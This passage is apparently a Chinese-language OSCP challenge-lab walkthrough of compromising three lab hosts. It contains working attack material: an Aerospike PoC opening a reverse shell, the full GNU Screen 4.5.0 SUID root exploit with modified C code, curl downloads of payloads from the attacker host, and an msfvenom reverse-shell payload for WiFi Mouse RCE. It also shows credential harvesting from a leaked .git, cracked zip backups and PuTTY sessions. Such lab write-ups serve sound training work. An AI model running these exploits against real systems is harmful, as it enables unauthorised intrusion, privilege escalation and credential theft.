./CVE-2020-13151/CVE-2020-13151.py --ahost 10.11.12.13 --cmd 'echo MYPUBKEY > /root/.ssh/authorized_keys'
```
---
使用 POC，成功取得 reverse shell,並找到 local.txt
```bash
┌──(aeroenv)─(kali㉿kali)-[~/Desktop/OSCP A/CVE-2020-13151]
└─$ python3 CVE-2020-13151.py --ahost 192.168.145.143 --pythonshell --lhost 192.168.45.196 --lport 443 
[+] aerospike build info: 5.1.0.1

[+] looks vulnerable
[+] populating dummy table.
[+] writing to test.cve202013151
[+] wrote zTfLkmvFjvzmxkPT
[+] registering udf
[+] sending payload, make sure you have a listener on 192.168.45.196:443.....
```

```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ rlwrap nc -lvnp 443 
listening on [any] 443 ...
connect to [192.168.45.196] from (UNKNOWN) [192.168.145.143] 35062
/bin/sh: 0: can't access tty; job control turned off
$ whoami
aero
$ find / -name local.txt -type f 2>/dev/null
/home/aero/local.txt
```
> [!NOTE]
> 4444 port 無法連回 reverse shell

---
---

#### 2. 本地特權提升 (GNU Screen 4.5.0 SUID 提權)
搜尋 SUID，發現 `/usr/bin/screen-4.5.0` 有 SUID 權限
```bash
$ find / -perm -u=s -type f 2>/dev/null
/usr/lib/snapd/snap-confine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/bin/passwd
/usr/bin/at
/usr/bin/gpasswd
/usr/bin/fusermount
/usr/bin/sudo
/usr/bin/su
/usr/bin/screen-4.5.0

.............
```
---
使用 searchsploit 尋找，發現有本地提權漏洞
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ searchsploit screen 4.5.0
-------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                              |  Path
-------------------------------------------------------------------------------------------- ---------------------------------
GNU Screen 4.5.0 - Local Privilege Escalation                                               | linux/local/41154.sh
GNU Screen 4.5.0 - Local Privilege Escalation (PoC)                                         | linux/local/41152.txt
-------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```
---
下載腳本
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ searchsploit -m 41154
  Exploit: GNU Screen 4.5.0 - Local Privilege Escalation
      URL: https://www.exploit-db.com/exploits/41154
     Path: /usr/share/exploitdb/exploits/linux/local/41154.sh
    Codes: N/A
 Verified: True
File Type: Bourne-Again shell script, ASCII text executable
Copied to: /home/kali/Desktop/OSCP A/41154.sh
```

```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ cat 41154.sh 
#!/bin/bash
# screenroot.sh
# setuid screen v4.5.0 local root exploit
# abuses ld.so.preload overwriting to get root.
# bug: https://lists.gnu.org/archive/html/screen-devel/2017-01/msg00025.html
# HACK THE PLANET
# ~ infodox (25/1/2017)
echo "~ gnu/screenroot ~"
echo "[+] First, we create our shell and library..."
cat << EOF > /tmp/libhax.c
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
__attribute__ ((__constructor__))
void dropshell(void){
    chown("/tmp/rootshell", 0, 0);
    chmod("/tmp/rootshell", 04755);
    unlink("/etc/ld.so.preload");
    printf("[+] done!\n");
}
EOF
gcc -fPIC -shared -ldl -o /tmp/libhax.so /tmp/libhax.c
rm -f /tmp/libhax.c
cat << EOF > /tmp/rootshell.c
#include <stdio.h>
int main(void){
    setuid(0);
    setgid(0);
    seteuid(0);
    setegid(0);
    execvp("/bin/sh", NULL, NULL);
}
EOF
gcc -o /tmp/rootshell /tmp/rootshell.c
rm -f /tmp/rootshell.c
echo "[+] Now we create our /etc/ld.so.preload file..."
cd /etc
umask 000 # because
screen -D -m -L ld.so.preload echo -ne  "\x0a/tmp/libhax.so" # newline needed
echo "[+] Triggering..."
screen -ls # screen itself is setuid, so...
/tmp/rootshell
```
> [!NOTE]
> - 腳本過舊，需手動修改。
> - 目標端沒有 gcc，要先在 kali 編譯。

---
修改腳本並編譯
```c
// libhax.c

#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <sys/stat.h> // 修正：包含 chmod 所需的頭文件

__attribute__ ((__constructor__))
void dropshell(void){
    // 設置新的 SUID 文件目標：/tmp/rootshell
    chown("/tmp/rootshell", 0, 0);
    chmod("/tmp/rootshell", 04755);

    // 清理 /etc/ld.so.preload
    unlink("/etc/ld.so.preload");

    printf("[+] SUID shell set on /tmp/rootshell!\n");
}
```

```c
// rootshell.c

#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <stdlib.h>

int main(void){
    // 設置所有權限為 root (0)
    setuid(0);
    setgid(0);
    seteuid(0);
    setegid(0);

    // 執行 /bin/sh (Shell)
    execl("/bin/sh", "sh", NULL);

    perror("execl");
    return 1;
}
```

```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ gcc -fPIC -shared -ldl -o libhax.so libhax.c

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ gcc -static -o rootshell rootshell.c
```
---
將檔案下載到目標 `/tmp`，並變更權限
```bash
$ curl http://192.168.45.196:3000/libhax.so -o /tmp/libhax.so
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 15528  100 15528    0     0  72560      0 --:--:-- --:--:-- --:--:-- 72560

$ curl http://192.168.45.196:3000/rootshell -o /tmp/rootshell
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  790k  100  790k    0     0  1295k      0 --:--:-- --:--:-- --:--:-- 1295k

$ chmod +x /tmp/rootshell
```
---
執行提權
```bash
$ cd /etc
$ umask 000
$ screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
```
---
觸發 exploit，成功取得 root 權限，並找到 proof.txt
```bash
$ screen -ls
' from /etc/ld.so.preload cannot be preloaded (cannot open shared object file): ignored.
[+] SUID shell set on /tmp/rootshell!
No Sockets found in /tmp/screens/S-aero.

$ /tmp/rootshell
whoami
root

find / -name proof.txt 2>/dev/null
/root/proof.txt
```

> [!NOTE]
> 將後半部分直接寫成自動化執行腳本：
> ```bash
> #!/bin/bash
> # 腳本名稱: run_screen_exploit.sh
> # 功能: 執行 GNU Screen 4.5.0 本地提權的後半段。
> # 前提: /tmp/libhax.so 和 /tmp/rootshell 必須已經傳輸到目標機器上。
> 
> SHELL_FILE="/tmp/rootshell"
> LIB_FILE="/tmp/libhax.so"
> 
> echo "=== Screen SUID Exploit Runner ==="
> if [ ! -f "$SHELL_FILE" ] || [ ! -f "$LIB_FILE" ]; then
>     echo "[!] 錯誤: 缺少核心 Exploit 文件！"
>     exit 1
> fi
> 
> cd /etc
> umask 000
> screen -D -m -L ld.so.preload echo -ne "\x0a$LIB_FILE"
> screen -ls 
> $SHELL_FILE
> ```

> [!NOTE]
> 丟入 linpeas，發現 CVE-2026-43284 也可以提權：
> ```bash
> $ curl http://192.168.45.196:3000/CVE-2026-43284/CVE-2026-43284 -o /tmp/CVE-2026-43284 
> $ cd /tmp
> $ chmod +x ./CVE-2026-43284
> $ ./CVE-2026-43284
> # whoami
> root
> ```

### 192.168.x.144 (Linux)

#### 1. 偵察與 Git 儲存庫洩漏憑證挖掘
對目標 nmap 掃描，發現 `.git` 洩漏
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nmap -Pn -sVC 192.168.151.144 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-02 21:17 -0400

..........

80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Home
|_http-generator: Nicepage 4.21.12, nicepage.com
|_http-server-header: Apache/2.4.52 (Ubuntu)
| http-git: 
|   192.168.151.144:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|     Last commit message: Security Update 
|     Remotes:
|_      https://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@github.com/PWK-Challenge-Lab/dev.git

..........
```
---
下載 `.git` 檔案
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ wget -r -np http://192.168.151.144/.git
--2026-06-02 21:29:00--  http://192.168.151.144/.git
Connecting to 192.168.151.144:80... connected.
HTTP request sent, awaiting response... 301 Moved Permanently
Location: http://192.168.151.144/.git/ [following]
--2026-06-02 21:29:00--  http://192.168.151.144/.git/
Reusing existing connection to 192.168.151.144:80.
HTTP request sent, awaiting response... 200 OK
Length: 4068 (4.0K) [text/html]
Saving to: ‘192.168.151.144/.git’

..............
```
---
查看 git log 紀錄，發現建立了 `database.php`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A/192.168.151.144]
└─$ git log                                     
commit 44a055daf7a0cd777f28f444c0d29ddf3ff08c54 (HEAD -> main)
Author: Stuart <luke@challenge.pwk>
Date:   Fri Nov 18 16:58:34 2022 -0500

    Security Update

commit 621a2e79b3a4a08bba12effe6331ff4513bad91a (origin/main, origin/HEAD)
Author: PWK-Challenge-Lab <118549472+PWK-Challenge-Lab@users.noreply.github.com>
Date:   Fri Nov 18 23:57:12 2022 +0200

    Create database.php

commit c9c8e8bd0a4b373190c4258e16e07a6296d4e43c
Author: PWK-Challenge-Lab <118549472+PWK-Challenge-Lab@users.noreply.github.com>
Date:   Fri Nov 18 23:56:19 2022 +0200

    Delete database.php

.............
```
---
查看操作的詳細內容，發現 `stuart : BreakingBad92`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A/192.168.151.144]
└─$ git show 621a2e79b3a4a08bba12effe6331ff4513bad91a
commit 621a2e79b3a4a08bba12effe6331ff4513bad91a (origin/main, origin/HEAD)
Author: PWK-Challenge-Lab <118549472+PWK-Challenge-Lab@users.noreply.github.com>
Date:   Fri Nov 18 23:57:12 2022 +0200

    Create database.php

diff --git a/configuration/database.php b/configuration/database.php
new file mode 100644
index 0000000..55b1645
--- /dev/null
+++ b/configuration/database.php
@@ -0,0 +1,19 @@
+<?php
+class Database{
+    private $host = "localhost";
+    private $db_name = "staff";
+    private $username = "stuart@challenge.lab";
+    private $password = "BreakingBad92";
+    public $conn;
+    public function getConnection() {
+        $this->conn = null;
+        try{
+            $this->conn = new PDO("mysql:host=" . $this->host . ";dbname=" . $this->db_name, $this->username, $this->password);
+            $this->conn->exec("set names utf8");
+        }catch(PDOException $exception){
+            echo "Connection error: " . $exception->getMessage();
+        }
+        return $this->conn;
+    }
+}
+?>
```
---
使用 `nxc` 驗證，發現可以登入 ssh
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ nxc ssh 192.168.151.144 -u stuart -p BreakingBad92       
SSH         192.168.151.144 22     192.168.151.144  [*] SSH-2.0-OpenSSH_8.9p1 Ubuntu-3
SSH         192.168.151.144 22     192.168.151.144  [+] stuart:BreakingBad92  Linux - Shell access!
```
---
ssh 登入，找 local.txt
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ ssh stuart@192.168.151.144
stuart@192.168.151.144's password: 
Welcome to Ubuntu 22.04.1 LTS (GNU/Linux 5.15.0-53-generic x86_64)

........

stuart@oscp:~$ find / -type f -name local.txt 2>/dev/null
/home/stuart/local.txt
```
---
---

#### 2. 備份檔 zip2john 破解與 Sudo 提權
丟 linpeas 掃描，發現 backup 檔案
```bash
╔══════════╣ Backup files (limited 100) (T1552.001)

..........

-rw-r--r-- 1 stuart stuart 26890 Apr  5  2018 /opt/backup/sitebackup1.zip
-rw-r--r-- 1 stuart stuart 25312 Mar  5  2020 /opt/backup/sitebackup3.zip
-rw-r--r-- 1 stuart stuart 24701 Nov 18  2022 /opt/backup/sitebackup2.zip

..........
```
---
將 backup 檔案下載回來破解，發現只有 `sitebackup3.zip` 可以解壓縮
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ scp stuart@192.168.151.144:/opt/backup/sitebackup1.zip .                     
stuart@192.168.151.144's password: 
sitebackup1.zip                                                                             100%   26KB 119.1KB/s   00:00    

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ scp stuart@192.168.151.144:/opt/backup/sitebackup2.zip .
stuart@192.168.151.144's password: 
sitebackup2.zip                                                                             100%   24KB 110.6KB/s   00:00    

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ scp stuart@192.168.151.144:/opt/backup/sitebackup3.zip .
stuart@192.168.151.144's password: 
sitebackup3.zip   
```

```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ 7z x sitebackup1.zip
......
ERRORS:
Is not archive

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ 7z x sitebackup2.zip
......
ERRORS:
Is not archive


┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ 7z x sitebackup3.zip
......
Enter password (will not be echoed):
```
---
將檔案轉成 john 格式並破解，取得密碼 `codeblue`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ zip2john sitebackup3.zip > sitebackup3.hash
ver 2.0 sitebackup3.zip/joomla/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/administrator/ is not encrypted, or stored with non-handled compression type
```
 
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ john sitebackup3.hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 19 password hashes with 19 different salts (ZIP, WinZip [PBKDF2-SHA1 256/256 AVX2 8x])
Loaded hashes with cost 1 (HMAC size) varying from 28 to 6535
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
codeblue         (sitebackup3.zip/joomla/language/.DS_Store)     
codeblue         (sitebackup3.zip/joomla/includes/app.php)     
codeblue         (sitebackup3.zip/joomla/web.config.txt)     
codeblue         (sitebackup3.zip/joomla/cli/joomla.php)     
codeblue         (sitebackup3.zip/joomla/cli/index.html)     
codeblue         (sitebackup3.zip/joomla/htaccess.txt)     
codeblue         (sitebackup3.zip/joomla/LICENSE.txt)     
codeblue         (sitebackup3.zip/joomla/includes/index.html)     
codeblue         (sitebackup3.zip/joomla/language/overrides/index.html)     
codeblue         (sitebackup3.zip/joomla/cache/index.html)     
codeblue         (sitebackup3.zip/joomla/includes/defines.php)     
codeblue         (sitebackup3.zip/joomla/README.txt)     
codeblue         (sitebackup3.zip/joomla/language/index.html)     
codeblue         (sitebackup3.zip/joomla/.DS_Store)     
codeblue         (sitebackup3.zip/joomla/includes/framework.php)     
codeblue         (sitebackup3.zip/joomla/index.php)     
codeblue         (sitebackup3.zip/joomla/configuration.php)     
codeblue         (sitebackup3.zip/joomla/robots.txt)     
codeblue         (sitebackup3.zip/joomla/tmp/index.html)     
19g 0:00:00:07 DONE (2026-06-02 22:31) 2.503g/s 5396p/s 102534c/s 102534C/s dyesebel..loserface1
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```
---
解壓縮檔案
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ 7z x sitebackup3.zip

7-Zip 26.01 (x64) : Copyright (c) 1999-2026 Igor Pavlov : 2026-04-27
 64-bit locale=en_US.UTF-8 Threads:128 OPEN_MAX:4096, ASM

Scanning the drive for archives:
1 file, 25312 bytes (25 KiB)

Extracting archive: sitebackup3.zip
--
Path = sitebackup3.zip
Type = zip
Physical Size = 25312

Enter password (will not be echoed):
Everything is Ok

Folders: 17
Files: 19
Size:       67063
Compressed: 25312

┌──(kali㉿kali)-[~/Desktop/OSCP A]
└─$ cd joomla           

┌──(kali㉿kali)-[~/Desktop/OSCP A/joomla]
└─$ ls
administrator  cli                htaccess.txt  index.php  libs         modules     robots.txt  web.config.txt
api            components         images        language   LICENSE.txt  plugins     templates
cache          configuration.php  includes      layouts    media        README.txt  tmp
```
---
在 `configuration.php` 找到 credential
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP A/joomla]
└─$ cat configuration.php 
<?php
class JConfig {
        public $offline = false;
        public $offline_message = 'This site is down for maintenance.<br>Please check back again soon.';
        public $display_offline_message = 1;
        public $offline_image = '';
        public $sitename = 'Challenge Lab';
        public $editor = 'tinymce';
        public $captcha = '0';
        public $list_limit = 20;
        public $access = 1;
        public $debug = false;
        public $debug_lang = false;
        public $debug_lang_const = true;
        public $dbtype = 'mysql';
        public $host = 'localhost';
        public $user = 'joomla';
        public $password = 'Password@1';
        public $db = 'jooml';
        public $dbprefix = 'o83rl_';
        public $dbencryption = 0;
        public $dbsslverifyservercert = false;
        public $dbsslkey = '';
        public $dbsslcert = '';
        public $dbsslca = '';
        public $dbsslcipher = '';
        public $force_ssl = 0;
        public $live_site = '';
        public $secret = 'Ee24zIK4cDhJHL4H';
        public $gzip = false;
        public $error_reporting = 'default';
        public $helpurl = 'https://help.joomla.org/proxy?keyref=Help{major}{minor}:{keyref}&lang={langcode}';
        public $offset = 'UTC';
        public $mailonline = true;
        public $mailer = 'mail';
        public $mailfrom = 'chloe@challenge.lab';
        public $fromname = 'Challenge Lab';
        public $sendmail = '/usr/sbin/sendmail';
        public $smtpauth = false;
        public $smtpuser = '';
        public $smtppass = '';
        public $smtphost = 'localhost';
        public $smtpsecure = 'none';
        public $smtpport = 25;
        public $caching = 0;
        public $cache_handler = 'file';
        public $cachetime = 15;
        public $cache_platformprefix = false;
        public $MetaDesc = '';
        public $MetaAuthor = true;
        public $MetaVersion = false;
        public $robots = '';
        public $sef = true;
        public $sef_rewrite = false;
        public $sef_suffix = false;
        public $unicodeslugs = false;
        public $feed_limit = 10;
        public $feed_email = 'none';
        public $log_path = '/var/www/html/joomla/administrator/logs';
        public $tmp_path = '/var/www/html/joomla/tmp';
        public $lifetime = 15;
        public $session_handler = 'database';
        public $shared_session = false;
        public $session_metadata = true;
} 
```
---
切換帳號至 `chloe : Ee24zIK4cDhJHL4H`，發現 `sudo -l` 可以直接提權
```bash
stuart@oscp:~$ su chloe
Password: 
chloe@oscp:/home/stuart$ sudo -l
Matching Defaults entries for chloe on oscp:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User chloe may run the following commands on oscp:
    (ALL : ALL) ALL
chloe@oscp:/home/stuart$ sudo su
root@oscp:/home/stuart#whoami
root
```
> [!NOTE]
> linpeas 也有掃出 CVE-2026-43284 可以提權。

### 192.168.x.145 (Windows)

#### 1. 偵察與 WiFi Mouse 遠端代碼執行 (RCE)
rustscan 掃描到 1978 port 開啟，查詢相關漏洞。

![](image/Pasted%20image%2020260724040344.png)

---
使用 searchsploit 查詢相關 POC
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ searchsploit WiFi Mouse
------------------------------------------------------------------- -------------------------------
 Exploit Title                                                     |  Path
------------------------------------------------------------------- -------------------------------
WiFi Mouse 1.7.8.5 - Remote Code Execution                         | windows/remote/49601.py
WiFi Mouse 1.7.8.5 - Remote Code Execution(v2)                     | windows/remote/50972.py
WiFi Mouse 1.8.3.2 - Remote Code Execution (RCE)                   | windows/remote/51072.py
WiFiMouse 1.8.3.4 - Remote Code Execution (RCE)                    | windows/remote/51016.sh
------------------------------------------------------------------- -------------------------------
Shellcodes: No Results
```
---
下載 POC 並執行
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ searchsploit -m 49601  
  Exploit: WiFi Mouse 1.7.8.5 - Remote Code Execution
      URL: https://www.exploit-db.com/exploits/49601
     Path: /usr/share/exploitdb/exploits/windows/remote/49601.py
    Codes: N/A
 Verified: True
File Type: Python script, ASCII text executable
Copied to: /home/kali/Desktop/49601.py

┌──(kali㉿kali)-[~/Desktop]
└─$ python3 49601.py                                              
USAGE: python 49601.py <target-ip> <local-http-server-ip> <payload-name>
```
---
建立 shell.exe 並 exploit
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.196 LPORT=443 -f exe -o shell.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: shell.exe

┌──(kali㉿kali)-[~/Desktop]
└─$ python3 -m http.server 888 
Serving HTTP on 0.0.0.0 port 888 (http://0.0.0.0:888/) ...
192.168.151.145 - - [03/Jun/2026 02:46:22] "GET /shell.exe HTTP/1.1" 200 -
192.168.151.145 - - [03/Jun/2026 02:46:22] "GET /shell.exe HTTP/1.1" 200 -
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ python2 49601.py 192.168.151.145 192.168.45.196:888 shell.exe                               
[+] 3..2..1..
[+] *Super fast hacker typing*
[+] Retrieving payload
[+] Done! Check Your Listener?
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ rlwrap nc -lvnp 443 
listening on [any] 443 ...
connect to [192.168.45.196] from (UNKNOWN) [192.168.151.145] 50344
Microsoft Windows [Version 10.0.19041.1]
(c) 2019 Microsoft Corporation. All rights reserved.

C:\WINDOWS\system32>whoami
whoami
oscp\offsec
```
---
取得 local.txt
```powershell
C:\WINDOWS\system32>powershell -c "ls C:\users -file -i local.txt -r -ea 0" 
powershell -c "ls C:\users -file -i local.txt -r -ea 0" 


    Directory: C:\users\offsec\Desktop


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----          6/2/2026  11:09 PM             34 local.txt
```
---
---

#### 2. PuTTY 憑證洩漏與 RDP 管理員存取
丟 winpeas 掃描，發現 plink 洩漏 credential
```bash
╔══════════╣ Putty Sessions
    RegKey Name: zachary
    RegKey Value: "&('C:\Program Files\PuTTY\plink.exe') -pw 'Th3R@tC@tch3r' zachary@10.51.21.12 'df -h'"
   =================================================================================================
```
---
使用 xfreerdp3 登入，發現 `zachary` 在 `Administrators` 群組，取得 proof.txt
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ xfreerdp3 /v:192.168.151.145 /u:zachary /p:'Th3R@tC@tch3r' +clipboard /dynamic-resolution

.........
```

```cmd
C:\Users\zachary>whoami
oscp\zachary

C:\Users\zachary>whoami /groups

GROUP INFORMATION
-----------------

Group Name                                                    Type             SID          Attributes                  
============================================================= ================ ============ ==================================================
Everyone                                                      Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account and member of Administrators group Well-known group S-1-5-114    Group used for deny only    
BUILTIN\Administrators                                        Alias            S-1-5-32-544 Group used for deny only    
BUILTIN\Users                                                 Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\REMOTE INTERACTIVE LOGON                         Well-known group S-1-5-14     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE                                      Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                              Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                                Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account                                    Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                                         Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication                              Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level                        Label            S-1-16-8192                              
```

```powershell
C:\WINDOWS\system32>powershell -c "ls C:\users -file -i proof.txt -r -ea 0"


    Directory: C:\users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          6/2/2026  11:09 PM             34 proof.txt
```